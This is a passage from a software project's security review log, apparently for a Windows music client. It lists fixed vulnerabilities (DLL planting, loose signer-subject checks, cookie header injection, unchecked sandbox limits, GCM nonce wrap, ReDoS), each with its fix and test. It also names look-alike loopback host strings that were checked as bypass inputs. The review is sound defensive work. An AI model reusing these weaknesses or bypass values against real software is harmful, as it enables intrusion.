| R-14 | Parser robustness: `%-1` decoded to 0xFF in `UrlDecode` (from_chars takes a sign); an empty SSE chunk split a CRLF and one event into two; a wrong-typed field in the cached context or `metadata.json` threw an uncaught `type_error` (local DoS from a damaged file), and a cached context with a future `fetched_at` was reused forever; the RESP parser's 64 KiB line cap didn't hold when the CRLF came in the same chunk; `RateLimiter::Acquire` over its capacity never returned | Low | Two hex digits; empty chunks keep the CR state; type- and range-checked reads; the cap holds for every line; over-capacity requests are refused at once | `StreamParsing.QueryHelpersRoundTrip`, `SseParser.ACrLfSplitByAnEmptyChunkIsStillOneLineEnding`, `SseParser.EveryThreeWayChunkingMatchesTheWholeStream`, `ContextBootstrap.WrongTypedCachedFieldsReadAsMissing` (also `IsWithinTtl`), `LibraryCache.WrongTypedFieldsTheSchemaAllowsReadAsMissing`, `RESP: the line cap holds whether or not the CRLF came with the line`, `RateLimiter.ARequestOverCapacityIsRefusedAtOnce` |

**Threats checked, not susceptible:**

| Threat | Why we're not exposed |
|---|---|
| A 401 resend repeating a mutation | A 401 is a refusal before the action; the one context refresh and resend stays for every endpoint |
| A POST that never reached the server being lost instead of retried | DNS, proxy-resolve and connect failures are still retried for every request: nothing was sent |
| Other look-alike loopback hosts (`0x7f.0.0.1`, `127.000.0.1`, `127.1`, `localhost`, `a@127.0.0.1`, `127.0.0.1%2e`) | Refused already, or by the exact-four-octets rule; covered by the loopback tests |

**Residual risk:** curl transparently reconnects once when a reused connection turns out to be dead before any response; that is libcurl's behaviour, not our retry loop, and not changed here. A mutation that timed out is reported as failed even if the server applied it; the next read shows the real state.

Sources: [RFC 9110 section 9.2.2, idempotent methods](https://www.rfc-editor.org/rfc/rfc9110#section-9.2.2), [curl CVE-2022-30115](https://curl.se/docs/CVE-2022-30115.html), [curl CVE-2022-27779](https://curl.se/docs/CVE-2022-27779.html), [JSON-RPC 2.0 specification](https://www.jsonrpc.org/specification).

### Own-code exploit review: OS, network, security and parsing findings (2026-12-10, ADR-0238)

**Scope:** the ADR-0238 diff: the signer checks in `release.yml`, `ci.yml`, `tools/dev-shell.ps1`, `tools/package.ps1`, `tools/signing-selftest.ps1` and `tools/webview2-fixed.ps1`; the delay-load hook (`ProcessHardening.cpp`); `JsSandbox::Start`/`Inspect` and `ytm-jsbox`; `ShellRegistration` (Run key); `AesGcm`, `Hash`, `EncryptedFile`; the secret wipes in `Hash::HkdfSha256`, `ConnectPairing` and `MigrationService::ConnectSpotify`; `AudioCacheManager`'s key load; `ThumbnailCache::RewriteSize`; `Mp4EditList`; `CookieJar::ToHeader`; `ContextBootstrap::ExtractYtcfg`; `HttpClient`'s proxy; the Jam gateway's close codes.

Method: each finding from the OS, networking, security and parsing lessons was checked against the code at 9f3bff8 and fixed only when the code was wrong; where a test could fail before the fix it does. Web content was read as data.

**Findings (fixed in this batch):**

| ID | Finding | Severity | Fix | Test |
|---|---|---|---|---|
| R-15 | Release and CI trusted vcpkg, Inno Setup and the WebView2 runtime when the signer subject merely *contained* `O=Microsoft Corporation` or `O=Pyrsys B.V.`: any valid Authenticode certificate whose subject held that text (in a CN or OU, say) passed | Medium (a build-tool swap in CI would sign and ship) | Exact, case-sensitive subject for vcpkg and ISCC (checked against the installed copies); the O= attribute anchored to a whole RDN where Microsoft's CN varies (WebView2, self-test, `webview2-fixed.ps1`) | Manual: the subjects of the local vcpkg.exe and ISCC.exe match the pinned strings (no workflow test harness) |
| R-16 | The delay-load hook returned null when System32 had no loadable copy; delayimp then called `LoadLibraryEx(Name, nullptr, 0)`, whose search starts in the application folder, so a DLL planted next to the exe loaded | Medium (needs write access to the install folder, which a per-user install gives the user's own processes) | The hook raises delayimp's own `ERROR_MOD_NOT_FOUND` exception instead | `ProcessHardening.ADelayLoadMissingFromSystem32FailsInsteadOfSearchingTheExeFolder` |
| R-17 | JS sandbox: `CreateJobObjectW`, both `SetInformationJobObject` calls, `SetHandleInformation` and `InitializeProcThreadAttributeList` were unchecked, so the box could run with no CPU, memory or process limits; a failed second `CreatePipe` leaked the first pipe's child end | Medium (the limits are the second wall after the AppContainer) | Every call checked, fail closed (no box, the fallback plays); handles closed on each error path; `Inspect` reads the job limits back from the kernel | `JsSandbox.ChildIsACapabilitylessAppContainerWithMitigations` (now asserts the job limits) |
| R-18 | `ytm-jsbox`: a request field of the wrong type made `json::value()` throw, and a result holding a lone surrogate made `dump()` throw; nothing caught either, so the box died with every call in flight | Low (local DoS of native playback; the engine restarts the box) | Type-checked readers with clamped ranges; replies dumped with `error_handler_t::replace` | `JsSandbox.WrongTypedRequestFieldsGetRepliesNotACrash`, `JsSandbox.ALoneSurrogateInAResultIsReplacedNotFatal` |
| R-19 | The Run-key reader passed `RRF_RT_REG_SZ` without `RRF_NOEXPAND`, which also accepts `REG_EXPAND_SZ` and returns it expanded: a `%VAR%` command read as ours | Low | `RRF_NOEXPAND`: an expandable value counts as absent | `ytm_platform_tests` `ShellRegistrationWritesAndRemovesHkcuKeys` (a REG_EXPAND_SZ Run value reads as absent) |
| R-20 | CNG lengths are `ULONG`: `AesGcm::Seal/Open/RandomBytes` and `HmacSha256` cast `size_t` down, so input over 4 GiB was processed only in part; `Hash::Digest` ignored `BCryptHash`'s status and could return a zero digest; `EncryptedFile` let a file reach more than 2^32 chunks (the u32 index in the nonce wraps: nonce reuse under one key) and trusted any plaintext size in the header | Medium in principle, Low in practice (needs > 4 GiB in one call or a 16 TiB file) | Refused over `ULONG`; the hash feeds pieces and aborts on a CNG failure; `EncryptedFile::ChunkCount` caps at 2^32 on write and on open | `AesGcm.InputsOver4GiBAreRefusedNotTruncated`, `EncryptedFile.ChunkCountStopsBeforeTheIndexWraps` |
| R-21 | Secrets left in freed memory: HKDF's key stream past the requested length and on its error path; the Spotify PKCE verifier on every exit but success; the Connect group secret's encoded copies in `Grant` and `OnGranted`, and a generated key when `Begin` failed | Low (memory disclosure needs a second bug or a dump) | Wiped on every path (`SecureZeroMemory` on the JSON's own string via `get_ref`, a scope guard for the verifier) | None: local buffers aren't observable from a test |
| R-22 | `AudioCacheManager` read a key file it couldn't open (locked by an antivirus scan or a backup) as empty, judged the key unusable and made a new one: the whole cache became unreadable | Low (data loss: every cached track refetched) | A read failure is an `IoError`: no cache this run, the key is kept | `AudioCacheManager.ALockedKeyFileIsAnErrorNotANewKey` |
| R-23 | Remote input with super-linear cost: `ThumbnailCache` ran `std::regex` (recursive backtracking in MSVC) on a URL from a response; `ExtractYtcfg` scanned to the end of the page for every unclosed `ytcfg.set({`, quadratic | Low (DoS from a hostile or broken response) | A linear suffix scan with the regex's exact semantics; 64 markers at most, 8 MiB per object | `ThumbnailCache.SizeRewriteMatchesTheOldPatternAndIsLinear`, `ContextBootstrap.ManyUnclosedYtcfgMarkersCostLinearTime` |
| R-24 | `Mp4EditList` read the `mdhd` version byte before checking the box had one: an empty `mdhd` at the end of `moov` read one byte past the buffer | Low (the decoder's MP4 gate rejects such a file first) | Bounds check before the read | `Mp4EditList.AnEmptyMdhdAtTheEndOfTheMoovIsNotReadPastTheBuffer` |
| R-25 | `CookieJar::ToHeader` joined names and values unchecked: a stored or imported cookie holding `;` added cookies, and CR/LF added header lines | Low (the cookies come from the user's own file or YouTube's answers) | Cookies with `;` or control characters (and `=` or a space in the name) are left out of the header | `CookieJar.HeaderLeavesOutCookiesThatWouldSplitTheHeader` |
| R-26 | `HttpClient` used the Windows proxy for every host, ignoring the bypass list, so intranet or excluded hosts went through the proxy | Low (privacy and reachability) | The bypass list becomes `CURLOPT_NOPROXY` (`*.x`, IPv4 `a.b.*` as CIDR, `<local>` as loopback, `*`); entries curl can't express keep the proxy | `HttpClient.ProxyBypassListBecomesCurlNoProxy` |

**Threats checked, not susceptible:**

| Threat | Why we're not exposed |
|---|---|
| Widening the proxy bypass by translation (a pattern that bypasses more than Windows would) | Only exact forms are translated; any other wildcard, `host:port` and malformed entries are dropped, so those hosts keep the proxy |
| A delay-loaded DLL found in the current directory | `SetDefaultDllDirectories(LOAD_LIBRARY_SEARCH_DEFAULT_DIRS)` leaves the current directory out of every search (the application folder is in it, which is why the hook no longer hands a miss back to delayimp) |
| Cookie values with `=` (base64 padding in real Google cookies) being dropped | `=` is allowed in values; only names refuse it |

**Residual risk:** a PAC script (`lpszAutoConfigUrl`) and proxy auto-detection are still not evaluated, and the proxy is read once per run; the Jam transport uses WinHTTP's automatic proxy and is unaffected. WinINet's `<local>` (any dotless name) is narrowed to the loopback names, so dotless intranet hosts still use the proxy. The signer pins must be updated by hand when Microsoft or Pyrsys renews a certificate with a different subject; the build then fails closed.

Sources: [Delay load helper and hooks](https://learn.microsoft.com/en-us/cpp/build/reference/understanding-the-helper-function), [RegGetValueW flags](https://learn.microsoft.com/en-us/windows/win32/api/winreg/nf-winreg-reggetvaluew), [WinHttpGetIEProxyConfigForCurrentUser](https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpgetieproxyconfigforcurrentuser), [CURLOPT_NOPROXY](https://curl.se/libcurl/c/CURLOPT_NOPROXY.html), [RFC 6265 section 4.1.1](https://www.rfc-editor.org/rfc/rfc6265#section-4.1.1), [NIST SP 800-38D section 8.3 (GCM invocation limits)](https://csrc.nist.gov/pubs/sp/800/38/d/final).
